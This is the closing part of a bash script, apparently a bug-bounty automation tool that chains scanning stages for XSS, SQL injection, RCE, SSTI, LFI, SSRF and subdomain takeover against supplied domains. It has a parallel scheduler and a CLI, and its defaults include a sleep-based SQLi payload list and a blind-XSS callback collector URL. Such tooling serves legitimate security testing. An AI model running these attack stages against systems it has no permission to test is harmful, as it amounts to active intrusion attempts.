    printf '%-18s %s\n' "nuclei-fuzz"  "$(_count "$v/nuclei-fuzz.txt")"
    printf '%-18s %s\n' "js-secrets"   "$(_count "$v/js-secrets.txt")"
    echo "---------------- nuclei ---------------------"
    printf '%-18s %s\n' "info"     "$(_count "$OUT/$i/nuclei-results/info.txt")"
    printf '%-18s %s\n' "low"      "$(_count "$OUT/$i/nuclei-results/low.txt")"
    printf '%-18s %s\n' "medium"   "$(_count "$OUT/$i/nuclei-results/medium.txt")"
    printf '%-18s %s\n' "high"     "$(_count "$OUT/$i/nuclei-results/high.txt")"
    printf '%-18s %s\n' "critical" "$(_count "$OUT/$i/nuclei-results/critical.txt")"
    echo "============================================="
} | tee "$s"
}

_end() {
echo -e "
  *  *  *

${BOLDGREEN} End${ENDCOLOR} ${BOLDRED}<3${ENDCOLOR} ✌️  >>  $i"
echo "
End <3 $i " | _note

duration=$SECONDS
echo "Scan completed in : $(($duration / 60)) minutes and $(($duration % 60)) seconds."
}

####################################
# ==> SCHEDULER

# _stage_fn <name> : print the function that implements a stage.
_stage_fn() {
    case "$1" in
        subenum) echo _sub-enmu ;;
        takeover) echo _sub-takeover ;;
        screenshot) echo _screenshot ;;
        urls) echo _urls ;;
        js) echo _js ;;
        param-xss) echo _param-xss ;;
        path-xss) echo _path-xss ;;
        knoxss) echo _knoxss ;;
        fuzz) echo _fuzz ;;
        sqli) echo _SQLi ;;
        rce) echo _rce ;;
        blind-rce) echo _blind-rce ;;
        htmli) echo _htmli ;;
        open-redirect) echo _open-redirect ;;
        cors) echo _cors ;;
        exposures) echo _exposures ;;
        crlf) echo _CRLF ;;
        ssti) echo _SSTI ;;
        dalfox) echo _dalfox ;;
        lfi) echo _lfi ;;
        ssrf) echo _SSRF ;;
        nuclei) echo _nuclei ;;
        s3) echo _s3 ;;
        *) return 1 ;;
    esac
}

# _stage_active <name> : 0 if the stage should run given --only / --skip.
_stage_active() {
    local snm="$1"
    if [ -n "$ONLY" ]; then case ",$ONLY," in *",$snm,"*) ;; *) return 1 ;; esac; fi
    if [ -n "$SKIP" ]; then case ",$SKIP," in *",$snm,"*) return 1 ;; esac; fi
    return 0
}

# _run_stage <name> : honour selection + resume, run it, then mark done.
_run_stage() {
    local snm="$1" fn marker
    _stage_active "$snm" || return 0
    fn=$(_stage_fn "$snm") || { echo -e "${BOLDYELLOW}warning:${ENDCOLOR} unknown stage '$snm'"; return 0; }
    marker="$OUT/$i/.done/$snm"
    if [ -n "$RESUME" ] && [ -f "$marker" ]; then
        echo -e "${BOLDYELLOW}resume:${ENDCOLOR} skipping $snm (already done)"
        return 0
    fi
    "$fn"
    mkdir -p "$OUT/$i/.done" && : > "$marker"
}

# _run_group <stage...> : run stages respecting the JOBS concurrency limit.
_run_group() {
    local snm
    if [ "$JOBS" -le 1 ]; then
        for snm in "$@"; do _run_stage "$snm"; done
    else
        for snm in "$@"; do
            while [ "$(jobs -rp | wc -l | tr -d ' ')" -ge "$JOBS" ]; do sleep 0.3; done
            _run_stage "$snm" &
        done
        wait
    fi
}

_main() {
_banner

if [ "$JOBS" -le 1 ]; then
    # ---- sequential (default) : original workflow order ----
    local snm
    for snm in "${STAGES_ORDER[@]}"; do _run_stage "$snm"; done
else
    # ---- parallel : dependency-aware phases, bounded by -j ----
    _run_group subenum
    ( _run_stage nuclei ) &            # longest independent stage runs in background
    npid=$!
    _run_group takeover screenshot crlf urls                                   # barrier: urls ready
    _run_group js cors exposures                                               # js enriches param-urls before injection stages
    _run_group param-xss path-xss knoxss fuzz sqli rce blind-rce open-redirect ssti lfi ssrf
    _run_group htmli dalfox            # need xss-fails from param-xss
    wait "$npid" 2>/dev/null           # nuclei results feed s3 + summary
    _run_stage s3                      # runs alone last (recursively greps the output dir)
fi

_summary
_end
}

##################################
# ==> CLI

domain=
domains=

_usage() {
    echo "Usage:
    ./25.sh -d example.com
    ./25.sh -dl targets.txt

Options:
    -d   <domain>     scan a single domain
    -dl  <file>       scan a list of domains (one per line)
    -j   <N>          concurrency (default 1 = sequential; >1 = parallel)
    --only  a,b,c     run ONLY these stages
    --skip  a,b,c     skip these stages
    --resume          skip stages already completed (per-domain .done markers)
    --stages          list all stage names and exit
    -h, --help        show this help

Stages:
    ${STAGES_ORDER[*]}

Environment overrides:
    OUTPUT_DIR     output base dir   (default: \$HOME/output-25)
    TEMPLATES_DIR  nuclei-templates  (default: \$HOME/nuclei-templates)
    MY_TEMPLATES   custom templates  (default: \$TEMPLATES_DIR/my-templates)
    SQLI_PAYLOADS  sqli payload list (default: \$HOME/payloads/sqli-sleep10.txt)
    XSS_CALLBACK   dalfox blind-xss  (default: https://xss.report/c/babutesting)
    KNOXSS_KEY     KNOXSS API key    (required for the knoxss stage)
    KNOXSS_RATE    seconds between KNOXSS calls (default: 4)
    JOBS           default concurrency if -j not given (default: 1)"
}

_check_names() {   # warn on unknown stage names in a comma list
    local n; local IFS=','
    for n in $1; do
        [ -z "$n" ] && continue
        case "$VALID_STAGES" in *" $n "*) ;; *) echo -e "${BOLDYELLOW}warning:${ENDCOLOR} unknown stage '$n' (see --stages)" ;; esac
    done
}

_targets() {
    [ -n "$domain" ] && printf '%s\n' "$domain"
    if [ -n "$domains" ]; then
        if [ -f "$domains" ]; then
            cat "$domains"
        else
            echo -e "${BOLDRED}error:${ENDCOLOR} target list not found -> $domains" >&2
        fi
    fi
}

_cli() {
    # ---- argument flags ----
    while [ -n "$1" ]; do
        case $1 in
            -d)        domain=$2; shift ;;
            -dl)       domains=$2; shift ;;
            -j)        JOBS=$2; shift ;;
            --only)    ONLY=$2; shift ;;
            --skip)    SKIP=$2; shift ;;
            --resume)  RESUME=1 ;;
            --stages)  echo "${STAGES_ORDER[*]}"; exit 0 ;;
            -h|--help) _usage; exit 0 ;;
            *)
                echo -e "${BOLDRED}Unknown option:${ENDCOLOR} $1"
                _usage
                exit 1 ;;
        esac
        shift
    done

    # ---- validate ----
    case $JOBS in ''|*[!0-9]*) echo -e "${BOLDRED}error:${ENDCOLOR} -j needs a number"; exit 1 ;; esac
    [ "$JOBS" -lt 1 ] && JOBS=1
    [ -n "$ONLY" ] && _check_names "$ONLY"
    [ -n "$SKIP" ] && _check_names "$SKIP"

    if [ -z "$domain" ] && [ -z "$domains" ]; then
        _usage
        exit 1
    fi

    # verify tooling once, before touching any target
    _preflight

    mkdir -p "$OUT/logs"

    while IFS= read -r i; do
        i=$(printf '%s' "$i" | tr -d '[:space:]')
        [ -z "$i" ] && continue
        logfile="$OUT/logs/$i-$(date +%Y%m%d-%H%M%S).log"
        _main 2>&1 | tee -a "$logfile"
    done < <(_targets | sort -u)
}

# Only run when executed directly (allows sourcing for tests/reuse).
if [ "${BASH_SOURCE[0]}" = "${0}" ]; then
    _cli "$@"
fi
